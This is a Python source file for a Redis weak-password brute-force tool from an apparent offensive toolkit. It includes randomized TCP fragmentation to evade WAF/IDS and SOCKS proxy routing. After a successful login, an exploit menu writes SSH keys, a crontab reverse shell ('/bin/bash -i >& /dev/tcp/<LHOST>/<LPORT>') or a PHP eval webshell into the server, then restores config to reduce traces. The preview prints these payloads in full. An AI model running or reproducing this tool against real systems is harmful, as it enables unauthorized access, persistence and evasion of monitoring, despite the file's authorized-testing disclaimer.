#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : PycharmProject
@File : redis_brute.py
@Author : 星澄河阮
@Time : 2026/6/25
@脚本说明 :
============================================================================
Redis 弱口令爆破工具(TCP 全随机分片,用于绕过 WAF/IDS)
仅限授权测试使用 — 未经授权对系统进行攻击属违法行为。
============================================================================

【环境要求】
  Python 3.8+ (3.8 / 3.12 验证通过)
  第三方依赖:无(纯标准库)

【核心特性】
  TCP 发送全随机分片:每次发送随机切割字节流(3-6 段)+ 段间随机 sleep(0.05-0.3s),
  默认对所有命令启用,无需外部开关,用于绕过依赖"完整命令匹配"的 WAF/IDS。

【命令行参数】
  -H / --host          单目标 IP(必填)
  -p / --port          端口 (默认 6379)
  -PASS / --passwords  密码字典文件 (默认 passwd.txt)
  -t / --threads       线程数 (默认 10)
  --timeout            连接超时秒数 (默认 3)
  --delay              每次尝试间隔秒数 (默认 0,推荐 0.1 防封)
  --max-errors         连续协议错误上限,达到即停止 (默认 100)
  --output             发现的弱口令落盘文件
  -h / --help          查看帮助

【典型使用示例】
  1) 单目标爆破,慢速防封
     python redis_brute.py -H 192.168.88.66 -PASS passwd.txt -t 5 --delay 0.2

  2) 单主机爆破,结果落盘
     python redis_brute.py -H 192.168.88.66 -PASS passwd.txt -t 10 \\
         --output found.txt

【漏洞利用菜单(爆破成功后自动提示进入)】
  输入 y 进入交互式菜单,可选项:
       1) 写入 SSH 公钥        — 写入 /root/.ssh/authorized_keys
       2) 写入 crontab 反弹    — 写入 /var/spool/cron/root
       3) 写入 WebShell        — 写入 /opt/lampp/htdocs/ 或 /var/www/html/ 等
       0) 退出
  利用完成后会自动恢复 CONFIG SET dir/dbfilename 原值,降低留痕。
  所有利用命令(SSH 公钥/crontab/WebShell)与登录爆破走同一通道,
  均自动 TCP 全随机分片发送,绕过依赖"完整命令匹配"的 WAF/IDS。

【输出与日志】
  - 控制台 + 文件日志双通道(默认 INFO 级别)
  - 发现的弱口令以 mask 形式显示(前2+末1字符,中间 ***)
  - --output 指定文件以追加方式落盘,文件权限 0600
  - 错误归三类:DENIED(密码错)/ UNREACHABLE(网络错)/ ERROR(协议错)

【故障排查】
  - 大量 UNREACHABLE → 网络/防火墙问题,增大 --timeout
  - 爆破提前终止 → 调高 --max-errors(默认 100)
"""
from __future__ import annotations
import argparse
import logging
import os
import sys
from pathlib import Path

from tools.redis_brute_io import load_passwords
from tools.net_utils import precheck_port  # L1:统一下沉
from tools.redis_utils import (
    LoginStatus,
    try_redis_login,
    unauthorized_public_key,
    unauthorized_reverse_shell,
    unauthorized_webshell,
)
from tools.brute_runner import run_brute  # R1 通用主循环
from tools.result_writer import mask_credential, save_result
from tools.waf_detect import WafMode, probe_waf, prompt_user_waf_mode  # WAF Round
from tools.proxy_chain import (  # v2.2.0 P1-3: 协议级代理 (SOCKS5)
    _ensure_socks_available,
    parse_proxy_args,
    patch_socket_create_connection,
)
from setting.color import env_disables_color, cprint  # codereview M1+M3: 走 baseline 统一接口 + GBK-safe print

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

# Redis 弱密码优先顺序(无密码也尝试,因为部分 Redis 裸奔)
# Round 1:扩展 REDIS_PRIORITY 4→9 条,覆盖 Redis 厂商默认 / Docker 镜像默认 /
# Top 弱口令 / 管理后台 / 测试环境。优先级排序参考 mysql 调优的 priority 思路。
# 2026-06-28 追加 '666888' (内网常见纯数字弱口令,88.66 靶机实测命中)
REDIS_PRIORITY = [
    '',           # Redis 裸奔(无密码,部分公网 Redis 仍存在)
    'redis',      # 厂商默认
    'Redis@123',  # Redis 6+ 默认占位(部分教程留的)
    'redis123',   # Docker redis 镜像默认
    '123456',     # Top 弱口令
    '666888',     # Top 弱口令(纯数字,内网常见;88.66 靶机实测)
    'password',   # 通用占位
    'admin',      # 管理后台
    'test',       # 测试环境
]
MAX_ERRORS_DEFAULT = 100


def _validate_runtime_args(args):
    """startup 参数校验 (Round 2):与 scan_subdomain 对齐,防止参数静默接受跑出假结果.

    校验项:
    - threads >= 1 (ThreadPoolExecutor 拒绝 0/负数)
    - timeout > 0 (timeout=0 会立即 timeout, 假 NOT_FOUND)
    - delay >= 0 (负数会加速, 但语义错乱)
    - max_errors >= 1 (0 会首错即停, 误报"被 ban")

    :param args: argparse Namespace
    :raises SystemExit(2): 任一参数非法 (argparse 风格退出码)
    """
    if args.threads < 1:
        logger.error(f"--threads 必须 ≥ 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 ≥ 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 ≥ 1, 实际 {args.max_errors}")
        sys.exit(2)


def _validate_output_path(path):
    """--output 父目录 pre-check (Round 2):防止 save_result 吞 OSError 静默失败.

    :param path: --output 路径 (None 表示不落盘)
    :raises SystemExit(2): 父目录不存在
    """
    if path is None:
        return
    parent = Path(path).parent
    # parent == "" 表示当前目录, 永远存在
    if str(parent) and not parent.is_dir():
        logger.error(f"--output 父目录不存在: {parent}")
        sys.exit(2)


def _ensure_stderr_handler():
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler

    Round 6: 与 scan-* / mysql_brute 对齐。Python `logging.basicConfig` 是 idempotent 的
    (无 force 参数时只生效一次), 但 handler 列表可能在 dispatch 模式下被 darkhunter
    顶层入口先挂过; 这里再加一次是安全的 (StreamHandler 数量检查)。
    """
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args):
    """按 --verbose / --quiet / 默认 三档调 root logger level

    Round 6: 与 scan-host / scan-subdomain 对齐。
    - 默认 (无 -v, 无 --quiet): WARNING (只显示 [+] 命中 + WARNING/ERROR)
    - --verbose: INFO (显示进度日志 + ETA)
    - --quiet: CRITICAL (完全静音, logging.disable)
    """
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


# ============================================================
# Section: 单主机爆破
# ============================================================
def _resolve_waf_mode(args, host, port, timeout):
    """根据 --waf-mode 和探测结果, 决定是否启用 TCP 分片

    WAF Round (2026-06-28): 从"默认总是分片"反转为"opt-in"。
    与 mysql_brute._resolve_waf_mode 逻辑一致(直接复制;后续可下沉到 waf_detect)。

    优先级:
    1. --no-split-handshake (alias, 强制 off, 向后兼容 Round 3 之前的用户脚本)
    2. --waf-mode off (明确禁用分片)
    3. --waf-mode on  (明确启用分片)
    4. --waf-mode auto (默认, 探测后决定; 不明确时交互提示)

    :return: True=启用分片, False=禁用分片
    """
    # 1) alias 优先 (向后兼容)
    if args.no_split_handshake:
        logger.info("[] --no-split-handshake (alias) 强制禁用 TCP 分片")
        return False

    # 2) 用户明确指定
    if args.waf_mode == "off":
        logger.info("[] --waf-mode off 禁用 TCP 分片")
        return False
    if args.waf_mode == "on":
        logger.info("[] --waf-mode on 强制启用 TCP 分片")
        return True

    # 3) auto: 探测
    logger.info("[*] --waf-mode auto, 开始 WAF 探测...")
    try:
        result = probe_waf(host, port, protocol="redis", timeout=timeout)
    except Exception as e:
        logger.warning(f"[!] WAF 探测失败: {type(e).__name__}: {e}, 默认禁用分片")
        return False

    if result.detected is True:
        logger.info(f"[+] WAF 探测命中: {result.reason}, 启用 TCP 分片")
        return True
    if result.detected is False:
        logger.info(f"[] WAF 探测未命中: {result.reason}, 禁用 TCP 分片")
        return False

    # 不明确, 交互提示
    logger.warning(f"[!] {result.reason}")
    user_mode = prompt_user_waf_mode(result)
    if user_mode == WafMode.ON:
        return True
    if user_mode == WafMode.OFF:
        return False
    return False  # auto 默认 off


def scan_single(host, port, passwords, threads=10, timeout=3, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, server_type="auto", no_split=False,
                use_split=True, username=None, requirepass_only=False,
                proxy_type=None, proxy_host=None, proxy_port=None,
                proxy_skip_precheck=False,
                proxy_user=None, proxy_pass=None):
    """单主机爆破(走 TCP 全随机分片),返回 [(host, port, password), ...](R1:走 run_brute)

    Round 3: 加 server_type + no_split 参数, 透传到 try_redis_login → RedisRawClient。
    WAF Round: 加 use_split 主开关; no_split 保留作 alias。优先级 use_split > no_split。
    Round 4: 加 username (Redis 6+ ACL) + requirepass_only (强制不走 ACL)。

    v2.2.0 P1-3: proxy_type/host/port — 全部 socket.create_connection 走 SOCKS 代理
    (用 patch_socket_create_connection contextmanager 包住整个 run_brute)。
    v2.3.1 codereview Proxy-#1: precheck_port 移进 with 块。
    """
    use_split_final = use_split and not no_split
    if requirepass_only:
        # Round 4: 强制 server_type=5 (跳过 HELLO 2),不走 ACL
        effective_server_type = "5"
    else:
        effective_server_type = server_type

    ordered = list(dict.fromkeys([*REDIS_PRIORITY, *passwords]))

    def _try_login(host, port, pwd, timeout, delay):
        return try_redis_login(host, port, pwd, timeout=timeout, delay=delay,
                               username=username,
                               server_type=effective_server_type,
                               no_split=not use_split_final)

    tasks = [(host, port, pwd, timeout, delay) for pwd in ordered]
    # P1-3: 整个 run_brute 阶段 (含 precheck + worker 连接) 都走 SOCKS 代理
    # Proxy-#1: precheck 也移进 with 块 (代理启用时端口预探测也走 socks)
    with patch_socket_create_connection(proxy_type, proxy_host, proxy_port,
                                  proxy_user=proxy_user, proxy_pass=proxy_pass):
        if proxy_skip_precheck:
            logger.info(f"[*] --proxy-skip-precheck 跳过 {host}:{port} 端口预探测")
            precheck_ok = True
        else:
            precheck_ok = precheck_port(host, port, timeout=timeout)
        if not precheck_ok:
            logger.error(f"[-] {host}:{port} 端口不可达")
            return []
        ret = run_brute(
            try_login=_try_login,
            tasks=tasks,
            threads=threads, max_errors=max_errors,
            host_port_label=f"{host}:{port} (TCP 全随机分片已启用)" if use_split_final
                            else f"{host}:{port} (--waf-mode off 禁用分片)",
        )
    return [(t[0], t[1], t[2]) for t in ret["found"]]


# ============================================================
# Section: 漏洞利用菜单(dispatch dict,全部走 TCP 全随机分片)
# ============================================================
def exploit_menu(host, port, password, timeout=5):
    """漏洞利用菜单,使用 dispatch dict 派发

    三个利用方式都通过 RedisRawClient 调用 → 自动走全随机分片,
    写入 SSH 公钥 / crontab / WebShell 时无感知分片细节。

    Round 7: 所有 print 改 logger.info (4 件套兼容 --quiet / --no-color),
    timeout 透传到 3 个 unauthorized_* 函数 (默认 5s, 调用方传 args.timeout)。
    """
    masked = mask_credential(password)
    logger.info(f"[*] 目标: {host}:{port}  密码: {masked}")

    handlers = {
        '1': ('写入 SSH 公钥',
              lambda: unauthorized_public_key(host, port, password,
                                              input("请输入 SSH 公钥内容: ").strip(),
                                              timeout=timeout)),
        '2': ('写入 crontab 反弹 Shell',
              lambda: unauthorized_reverse_shell(
                  host, port, password,
                  input("反弹 IP: ").strip(),
                  input("反弹端口: ").strip(),
                  timeout=timeout)),
        '3': ('写入 WebShell',
              lambda: unauthorized_webshell(
                  host, port, password,
                  input("一句话木马代码: ").strip(),
                  input("Web 目录 (默认 /opt/lampp/htdocs/): ").strip() or "/opt/lampp/htdocs/",
                  input("文件名 (默认 shell.php): ").strip() or "shell.php",
                  timeout=timeout)),
    }

    logger.info("可用的利用方式:")
    for k, (label, _) in handlers.items():
        logger.info(f"  {k}) {label}")
    logger.info("  0) 退出")
    choice = input("请选择 (0-3): ").strip()
    if choice == '0':
        return

    handler = handlers.get(choice)
    if not handler:
        logger.warning("[!] 无效选项")
        return

    label, fn = handler
    logger.info(f"[*] 执行: {label}")
    try:
        if fn():
            logger.info(f"[+] {label} 成功")
        else:
            logger.warning(f"[-] {label} 失败")
    except ValueError as e:
        logger.warning(f"[!] 输入校验失败: {e}")
    except Exception as e:
        logger.warning(f"[!] 异常: {e}")


# ============================================================
# Section: CLI 入口
# ============================================================
def build_parser():
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染).

    Round 1 新增 epilog 4 场景示例, 与 mysql/ssh 对齐。
    """
    parser = argparse.ArgumentParser(
        description="Redis 弱口令爆破工具 (TCP 全随机分片,默认绕过 WAF/IDS)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""典型使用示例:
  1) 默认基线(推荐新目标)
     darkhunter brute redis-brute -H 192.168.88.66 -PASS passwd.txt -t 10
  2) 内网高速(无 WAF)
     darkhunter brute redis-brute -H 192.168.88.66 -t 20 --no-split-handshake
  3) 生产隐蔽(WAF/IDS 前)
     darkhunter brute redis-brute -H target.com -PASS passwd.txt -t 30 --delay 0.1
  4) ACL 用户爆破(Redis 6+)
     darkhunter brute redis-brute -H 192.168.88.66 -t 10 --username appuser

参数 --no-split-handshake 适用于内网无 WAF 场景, 可提升 5-10x 速度。
参数 --server-type 5 强制跳过 HELLO 2, 兼容 Redis 5.x 部署。
参数 --server-type 6/7 强制走 HELLO 2 AUTH, 防蜜罐探测误判。
参数 --username <name> 触发 Redis 6+ ACL 多用户爆破 (AUTH <user> <pwd>)。
参数 --requirepass-only 强制走传统 AUTH/PING 路径, 跳过 HELLO 2 探测, 兼容 Redis 5.x 部署。
参数 --dry-run-exploit 爆破成功后仅预览利用命令, 不真执行 (适合批量扫描场景)。
参数 -v / --verbose 显示 INFO 进度日志, --quiet 完全静音。
参数 --no-color 禁用 ANSI 颜色 (stdout 重定向到文件时用)。""",
    )
    parser.add_argument("-H", "--host", required=True, help="单个目标 IP")
    parser.add_argument("-p", "--port", type=int, default=6379)
    parser.add_argument("-PASS", "--passwords", default="passwd.txt")
    parser.add_argument("-t", "--threads", type=int, default=10,
                        help="线程数 (默认 10)")
    parser.add_argument("--timeout", type=int, default=3)
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数 (默认 0)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help="连续协议错误上限(默认 100)")
    parser.add_argument("--no-split-handshake", action="store_true",
                        help="禁用 TCP 全随机分片(无 WAF 场景 5-10x 加速,内网推荐)。"
                             "WAF Round: 保留作 --waf-mode off 的 alias")
    parser.add_argument("--waf-mode", choices=["auto", "on", "off"], default="auto",
                        help="WAF 探测模式 (WAF Round 2026-06-28): "
                             "auto=探测后决定 (默认), "
                             "on=强制启用分片, "
                             "off=禁用分片。默认行为从'总是分片'反转为'opt-in'。")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="显示 INFO 进度日志 (默认隐藏)")
    parser.add_argument("--quiet", action="store_true",
                        help="完全静音 (logging.disable CRITICAL, --help / 命中仍输出)")
    parser.add_argument("--no-color", action="store_true",
                        help="禁用 ANSI 颜色 (stdout 重定向到文件时用)")
    parser.add_argument("--dry-run-exploit", action="store_true",
                        help="爆破成功后仅预览漏洞利用命令, 不真执行 (防误操作)")
    parser.add_argument("--exploit", action="store_true",
                        help="命中弱口令后强制进入漏洞利用菜单 (默认非交互环境自动跳过)")
    parser.add_argument("--server-type", choices=["auto", "2", "5", "6", "7"], default="auto",
                        help="强制 Redis 版本(默认 auto 探测): "
                             "5=跳过 HELLO 2, 6/7=强制 HELLO 2 AUTH, "
                             "2=强制 RESP2 协议, auto=自动探测")
    parser.add_argument("--username", default=None,
                        help="Redis 6+ ACL 用户名(默认 None 走 default user 路径 `AUTH <pwd>`)")
    parser.add_argument("--requirepass-only", action="store_true",
                        help="强制不走 ACL(只测 requirepass 密码), 兼容 5.x 部署不探测 HELLO 2")
    parser.add_argument("--output", help="结果输出文件")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    # === v2.2.0 P1-3 协议级代理 (SOCKS4/5/HTTP CONNECT) ===
    # 三者同时传才生效; 只传一个或两个 → main() 校验失败 exit 2
    parser.add_argument("--proxy-type", choices=["socks4", "socks5", "socks5h", "http"],
                        default=None,
                        help="代理类型 (socks5/socks4/socks5h/http, 默认 None 不走代理)")
    parser.add_argument("--proxy-host", default=None,
                        help="代理主机 IP")
    parser.add_argument("--proxy-port", type=int, default=None,
                        help="代理端口")
    # === v2.3.1 codereview Proxy-#1: --proxy-skip-precheck ===
    parser.add_argument("--proxy-skip-precheck", action="store_true",
                        help="代理启用时跳过端口预探测 (with 块内 precheck_port 不再调); "
                             "默认 False (推荐保持预探测, 防代理挂时无效爆破)")
    # === v2.3.1 codereview Proxy-#11: --proxy-user/--proxy-pass ===
    # PySocks 1.7.1 不支持 SOCKS5 user/pass 鉴权 (RFC 1929 未实现),
    # 这俩 flag 当前仅占位 + warning; 完整鉴权需自实现 SOCKS5 协议握手,
    # v2.3.2 跟进。
    parser.add_argument("--proxy-user", default=None,
                        help="SOCKS5 代理鉴权用户名 (v3.0 RFC 1929 自实现, socks5/socks5h 生效)")
    parser.add_argument("--proxy-pass", default=None,
                        help="SOCKS5 代理鉴权密码 (v3.0 RFC 1929 自实现, socks5/socks5h 生效)")
    return parser


def main():
    """CLI 入口

    Round 6: 加 4 件套 (_ensure_stderr_handler / _set_log_level / --no-color / --dry-run-exploit)
    """
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    # Round 6: 日志级别 + 颜色控制 (早于 startup 校验, 让校验错误也走静音模式)
    _set_log_level(args)
    if args.no_color or env_disables_color():
        from setting.color import set_enabled
        set_enabled(False)

    # P1-3: 协议级代理参数校验 — 三者必须同传 (或同不传)
    # Proxy-#19: 异常时 parser.print_usage + exit 2 (argparse 风格退出码 + 用法提示)
    try:
        proxy_type, proxy_host, proxy_port, proxy_user, proxy_pass = parse_proxy_args(args, parser=parser)
    except (SystemExit, ValueError) as e:
        if isinstance(e, ValueError):
            logger.error(f"[--proxy-*] {e}")
            try:
                parser.print_usage(sys.stderr)
            except Exception:
                pass
            sys.exit(2)
        raise  # SystemExit 直接放行

    # Proxy-#11: --proxy-user 必须搭配 --proxy-pass; 反之亦然
    if (args.proxy_user and not args.proxy_pass) or (args.proxy_pass and not args.proxy_user):
        parser.error("[--proxy-*] --proxy-user 和 --proxy-pass 必须同时传")

    # Round 2: startup 校验
    _validate_runtime_args(args)
    _validate_output_path(args.output)

    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(2)

    passwords = load_passwords(args.passwords)
    if not passwords:
        logger.error("密码字典为空")
        sys.exit(2)

    # P1-3: 启用代理时打一行 INFO 日志 (含 PySocks ImportError 早失败)
    if proxy_type:
        # Proxy-#34: 抽 _ensure_socks_available 公共助手替代 4 份重复
        try:
            _ensure_socks_available(proxy_type)
            logger.info(
                f"[--proxy-*] 启用 {proxy_type} 代理: {proxy_host}:{proxy_port}"
                + (f" (user={args.proxy_user})" if args.proxy_user else "")
            )
        except ImportError as e:
            logger.error(
                f"[--proxy-*] PySocks 未安装, 无法使用代理: {e}. "
                f"pip install PySocks>=1.7.1 后重试。"
            )
            sys.exit(1)
        # Proxy-#11 v3.0 收尾: SOCKS5 user/pass 自实现 (RFC 1929) 已落地 (proxy_chain._socks5_connect_with_auth)
        if args.proxy_user:
            if proxy_type in ("socks5", "socks5h"):
                logger.info(
                    f"[--proxy-*] SOCKS5 user/pass 鉴权启用 (RFC 1929 自实现), proxy-chain 内握手"
                )
            else:
                logger.warning(
                    f"[--proxy-*] {proxy_type} 协议不支持 user/pass 鉴权, --proxy-user={args.proxy_user} 仍占位无效"
                )

    # WAF Round: 探测后决定是否分片
    use_split = _resolve_waf_mode(args, args.host, args.port, args.timeout)

    found = scan_single(
        args.host, args.port, passwords,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        server_type=args.server_type,
        no_split=(not use_split) or args.no_split_handshake,
        username=args.username,
        requirepass_only=args.requirepass_only,
        proxy_type=proxy_type, proxy_host=proxy_host, proxy_port=proxy_port,
        proxy_skip_precheck=args.proxy_skip_precheck,  # Proxy-#1
        proxy_user=proxy_user, proxy_pass=proxy_pass,  # v3.0 Proxy-#11
    )

    if not found:
        logger.info("未发现弱口令")
        return

    host, port, pwd = found[0]
    if args.output:
        try:
            save_result(args.output, f"{host}:{port} 密码: {mask_credential(pwd)}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'redis-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            # v2.3.0 codereview B-004: --report 必须 --output 非空;否则给明确指引并跳过
            if not args.output:
                logger.warning(
                    "[--report] 需要先传 --output 才能生成报告 (例: --output result.txt --report html). "
                    "已跳过报告生成。"
                )
                return 0
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")

    # Round 6: --dry-run-exploit 跳过交互菜单, 只预览
    if args.dry_run_exploit:
        logger.info(f"[DRY-RUN] {host}:{port} 命中弱口令 (已遮蔽), 跳过 exploit 菜单")
        cprint(f"\n[*] 预览: redis-cli -h {host} -p {port} -a {mask_credential(pwd)}")
        cprint(f"    1) CONFIG SET dir /root/.ssh && CONFIG SET dbfilename authorized_keys && SET hacker '<SSH 公钥>' && SAVE")
        cprint(f"    2) CONFIG SET dir /var/spool/cron && CONFIG SET dbfilename root && SET hacker '* * * * * /bin/bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' && SAVE  # 写入 crontab 反弹")
        cprint(f"    3) CONFIG SET dir /opt/lampp/htdocs/ && CONFIG SET dbfilename shell.php && SET hacker '<?php @eval($_POST[0]);?>' && SAVE")
        return

    # Round 7: --exploit 强制进入菜单 (跳过 y/n prompt)
    if args.exploit:
        exploit_menu(host, port, pwd, timeout=args.timeout)
        return

    # Round 7: 非交互环境默认跳过 (CI / 管道 / < /dev/null 不再死锁)
    # 优先级: --dry-run-exploit > --exploit > isatty > input(y/n)
    # isatty 检查必须在 input() 之前, 否则管道场景 input 会先消耗 stdin
    if not sys.stdin.isatty():
        logger.warning("[!] 非交互环境, 跳过漏洞利用菜单 (--exploit 强制进入 / --dry-run-exploit 预览)")
        return

    exploit = input("是否对该主机进行漏洞利用?(y/n): ").strip().lower()
    if exploit == 'y':
        exploit_menu(host, port, pwd, timeout=args.timeout)


if __name__ == "__main__":
    main()